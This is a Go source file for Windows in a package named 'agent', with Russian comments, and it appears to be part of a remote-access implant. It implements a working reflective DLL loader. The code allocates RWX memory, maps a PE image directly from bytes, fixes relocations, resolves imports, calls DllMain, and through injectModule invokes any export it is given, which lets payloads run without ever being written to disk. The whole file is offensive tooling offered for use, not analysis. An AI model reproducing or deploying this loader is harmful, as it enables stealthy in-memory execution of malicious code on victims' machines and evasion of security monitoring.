//go:build windows

package agent

// M5: рефлективный лоадер PE x64 — отображение DLL из памяти без LoadLibrary и файла на диске.

import (
	"bytes"
	"debug/pe"
	"encoding/binary"
	"errors"
	"fmt"
	"syscall"
	"unsafe"
)

var (
	procVirtualAlloc          = kernel32.NewProc("VirtualAlloc")
	procVirtualFree           = kernel32.NewProc("VirtualFree")
	procFlushInstructionCache = kernel32.NewProc("FlushInstructionCache")
	procLoadLibraryA          = kernel32.NewProc("LoadLibraryA")
	procGetProcAddress        = kernel32.NewProc("GetProcAddress")
	procSleep                 = kernel32.NewProc("Sleep")
	procGetCurrentProcess     = kernel32.NewProc("GetCurrentProcess")
)

const (
	memCommit        = 0x1000
	memReserve       = 0x2000
	memRelease       = 0x8000
	pageRWX          = 0x40
	pageR            = 0x02
	pageRW           = 0x04
	pageRX           = 0x20
	relDir64         = 10
	dllProcessAttach = 1
)

// mappedDLL — загруженная в память DLL (держим, чтобы не уехала).
type mappedDLL struct {
	base    uintptr
	size    uintptr
	name    string
	exports map[string]uintptr
}

var mapped []*mappedDLL

// rva2off — RVA → смещение в файле по таблице секций.
func rva2off(secs []*pe.Section, rva uint32) (uint32, error) {
	for _, s := range secs {
		start := s.VirtualAddress
		end := start + s.VirtualSize
		if rva >= start && rva < end {
			return rva - start + s.Offset, nil
		}
	}
	return 0, fmt.Errorf("RVA 0x%x вне секций", rva)
}

// reflectLoad — проверка и маппинг; возвращает загруженную DLL.
func reflectLoad(data []byte) (*mappedDLL, error) {
	f, err := pe.NewFile(bytes.NewReader(data))
	if err != nil {
		return nil, err
	}
	if f.FileHeader.Characteristics&0x2000 == 0 { // IMAGE_FILE_DLL
		return nil, errors.New("не DLL")
	}
	opt, ok := f.OptionalHeader.(*pe.OptionalHeader64)
	if !ok {
		return nil, errors.New("только PE32+ (x64)")
	}
	// собираем всю информацию до аллокации
	sizeOfImage := uint32(opt.SizeOfImage)
	sizeOfHeaders := uint32(opt.SizeOfHeaders)
	if sizeOfImage == 0 || sizeOfImage > 256<<20 {
		return nil, fmt.Errorf("SizeOfImage: %d", sizeOfImage)
	}
	entry := uint32(opt.AddressOfEntryPoint)
	secs := f.Sections

	base, _, _ := procVirtualAlloc.Call(0, uintptr(sizeOfImage), memCommit|memReserve, pageRWX)
	if base == 0 {
		return nil, errors.New("VirtualAlloc")
	}
	dll := &mappedDLL{base: base, size: uintptr(sizeOfImage), name: "reflect", exports: map[string]uintptr{}}
	success := false
	defer func() {
		if !success {
			procVirtualFree.Call(base, 0, memRelease)
		}
	}()

	// заголовки
	copyBytes(base, data[:min(len(data), int(sizeOfHeaders))])
	// секции (сырые данные в файле, не больше Size — иначе хвост не инициализирован)
	for _, s := range secs {
		if s.Size == 0 || s.Offset >= uint32(len(data)) {
			continue
		}
		n := min(s.Size, s.VirtualSize, uint32(len(data))-s.Offset)
		copyBytes(base+uintptr(s.VirtualAddress), data[s.Offset:s.Offset+n])
	}

	// релокации
	delta := base - uintptr(opt.ImageBase)
	if delta != 0 {
		if err := applyRelocs(f, data, base, delta); err != nil {
			return nil, err
		}
	}
	// импорты
	if err := resolveImports(f, data, base); err != nil {
		return nil, err
	}

	cur, _, _ := procGetCurrentProcess.Call()
	procFlushInstructionCache.Call(cur, base, uintptr(sizeOfImage))
	procSleep.Call(0) // сброс prefetch

	// DllMain(hinst, DLL_PROCESS_ATTACH, 0)
	if entry != 0 {
		addr := base + uintptr(entry)
		r, _, aerr := syscall.SyscallN(addr, base, dllProcessAttach, 0)
		if r == 0 {
			return nil, fmt.Errorf("DllMain вернул 0: %v", aerr)
		}
	}
	// собираем экспорты (нужны для повторного вызова)
	for _, name := range exportNames(f, data) {
		if a := exportAddr(f, data, base, name); a != 0 {
			dll.exports[name] = a
		}
	}
	mapped = append(mapped, dll)
	success = true
	return dll, nil
}

// copyBytes — копирование в чужую область памяти.
func copyBytes(dst uintptr, src []byte) {
	if len(src) == 0 {
		return
	}
	out := unsafe.Slice((*byte)(unsafe.Pointer(dst)), len(src))
	copy(out, src)
}

// applyRelocs — базовые релокации (только DIR64).
func applyRelocs(f *pe.File, data []byte, base uintptr, delta uintptr) error {
	dir, err := dataDir(f, 5)
	if err != nil {
		return err // нет таблицы — при ненулевом дельта некуда
	}
	if dir.Size == 0 {
		return nil
	}
	off, err := rva2off(f.Sections, dir.VirtualAddress)
	if err != nil {
		return err
	}
	end := off + dir.Size
	for off < end && off+8 <= uint32(len(data)) {
		page := binary.LittleEndian.Uint32(data[off:])
		block := binary.LittleEndian.Uint32(data[off+4:])
		if block < 8 {
			break
		}
		for i := off + 8; i < off+block && i+2 <= uint32(len(data)); i += 2 {
			v := binary.LittleEndian.Uint16(data[i:])
			if typ := v >> 12; typ == relDir64 {
				p := base + uintptr(page) + uintptr(v&0xfff)
				cur := *(*uint64)(unsafe.Pointer(p))
				*(*uint64)(unsafe.Pointer(p)) = cur + uint64(delta)
			}
		}
		off += block
	}
	return nil
}

// resolveImports — загрузка библиотек и запись адресов функций.
func resolveImports(f *pe.File, data []byte, base uintptr) error {
	dir, err := dataDir(f, 1)
	if err != nil || dir.Size == 0 {
		return nil
	}
	off, err := rva2off(f.Sections, dir.VirtualAddress)
	if err != nil {
		return err
	}
	for {
		if off+20 > uint32(len(data)) {
			break
		}
		desc := data[off:]
		oft := binary.LittleEndian.Uint32(desc[0:])
		nameRVA := binary.LittleEndian.Uint32(desc[12:])
		firstThunk := binary.LittleEndian.Uint32(desc[16:])
		if nameRVA == 0 {
			break
		}
		nameOff, err := rva2off(f.Sections, nameRVA)
		if err != nil {
			return err
		}
		lib := cString(data[nameOff:])
		h, err := syscall.LoadLibrary(lib)
		if err != nil {
			return fmt.Errorf("LoadLibrary %q: %w", lib, err)
		}
		thunk := oft
		if thunk == 0 {
			thunk = firstThunk
		}
		for {
			thOff, err := rva2off(f.Sections, thunk)
			if err != nil || thOff+8 > uint32(len(data)) {
				break
			}
			val := binary.LittleEndian.Uint64(data[thOff:])
			if val == 0 {
				break
			}
			var fn uintptr
			if val&0x8000000000000000 != 0 {
				ord := uint16(val & 0xffff)
				fn, err = syscall.GetProcAddress(h, "#"+itoa(int(ord)))
			} else {
				hnOff, err2 := rva2off(f.Sections, uint32(val))
				if err2 != nil {
					return err2
				}
				fn, err = syscall.GetProcAddress(h, cString(data[hnOff+2:]))
			}
			if err != nil {
				return fmt.Errorf("импорт: %w", err)
			}
			*(*uintptr)(unsafe.Pointer(base + uintptr(firstThunk))) = fn
			firstThunk += 8
			thunk += 8
		}
		off += 20
	}
	return nil
}

func dataDir(f *pe.File, n int) (pe.DataDirectory, error) {
	dd := f.OptionalHeader.(*pe.OptionalHeader64).DataDirectory
	if n >= len(dd) {
		return pe.DataDirectory{}, errors.New("нет каталога данных")
	}
	return dd[n], nil
}

func cString(b []byte) string {
	for i, c := range b {
		if c == 0 {
			return string(b[:i])
		}
	}
	return string(b)
}

func itoa(v int) string {
	if v == 0 {
		return "0"
	}
	var b [8]byte
	i := len(b)
	for v > 0 {
		i--
		b[i] = byte('0' + v%10)
		v /= 10
	}
	return string(b[i:])
}

// exportAddr — адрес экспорта по имени через каталог экспорта (0 — нет).
func exportAddr(f *pe.File, data []byte, base uintptr, name string) uintptr {
	dir, err := dataDir(f, 0)
	if err != nil || dir.Size == 0 || dir.VirtualAddress == 0 {
		return 0
	}
	off, err := rva2off(f.Sections, dir.VirtualAddress)
	if err != nil || off+40 > uint32(len(data)) {
		return 0
	}
	nFunctions := binary.LittleEndian.Uint32(data[off+20:])
	nNames := binary.LittleEndian.Uint32(data[off+24:])
	namesRVA := binary.LittleEndian.Uint32(data[off+32:])
	ordsRVA := binary.LittleEndian.Uint32(data[off+36:])
	namesOff, err := rva2off(f.Sections, namesRVA)
	if err != nil {
		return 0
	}
	ordsOff, err := rva2off(f.Sections, ordsRVA)
	if err != nil {
		return 0
	}
	for i := uint32(0); i < nNames && i < 4096; i++ {
		if namesOff+4*i+4 > uint32(len(data)) || ordsOff+2*i+2 > uint32(len(data)) {
			break
		}
		nameRVA := binary.LittleEndian.Uint32(data[namesOff+4*i:])
		nameOff, err := rva2off(f.Sections, nameRVA)
		if err != nil {
			continue
		}
		if cString(data[nameOff:]) != name {
			continue
		}
		ord := binary.LittleEndian.Uint16(data[ordsOff+2*i:])
		if uint32(ord) >= nFunctions {
			break
		}
		funcRVA := binary.LittleEndian.Uint32(data[off+28:])
		fnOff, err := rva2off(f.Sections, funcRVA)
		if err != nil || fnOff+4*uint32(ord)+4 > uint32(len(data)) {
			return 0
		}
		return base + uintptr(binary.LittleEndian.Uint32(data[fnOff+4*uint32(ord):]))
	}
	return 0
}

// injectModule — маппинг и необязательный вызов экспорта.
func injectModule(data []byte, export string) (map[string]any, error) {
	dll, err := reflectLoad(data)
	if err != nil {
		return nil, err
	}
	out := map[string]any{"base": fmt.Sprintf("0x%x", dll.base), "size": dll.size}
	if export != "" {
		addr, ok := dll.exports[export]
		if !ok || addr == 0 {
			return nil, fmt.Errorf("экспорт %q не найден", export)
		}
		r, _, _ := syscall.SyscallN(addr)
		out["export"], out["ret"] = export, r
	}
	out["loaded"] = len(mapped)
	return out, nil
}

// exportNames — имена экспортов из каталога.
func exportNames(f *pe.File, data []byte) []string {
	dir, err := dataDir(f, 0)
	if err != nil || dir.Size == 0 || dir.VirtualAddress == 0 {
		return nil
	}
	off, err := rva2off(f.Sections, dir.VirtualAddress)
	if err != nil || off+36 > uint32(len(data)) {
		return nil
	}
	nNames := binary.LittleEndian.Uint32(data[off+24:])
	namesRVA := binary.LittleEndian.Uint32(data[off+32:])
	namesOff, err := rva2off(f.Sections, namesRVA)
	if err != nil {
		return nil
	}
	out := make([]string, 0, nNames)
	for i := uint32(0); i < nNames && i < 4096; i++ {
		if namesOff+4*i+4 > uint32(len(data)) {
			break
		}
		nameRVA := binary.LittleEndian.Uint32(data[namesOff+4*i:])
		nameOff, err := rva2off(f.Sections, nameRVA)
		if err != nil {
			continue
		}
		out = append(out, cString(data[nameOff:]))
	}
	return out
}
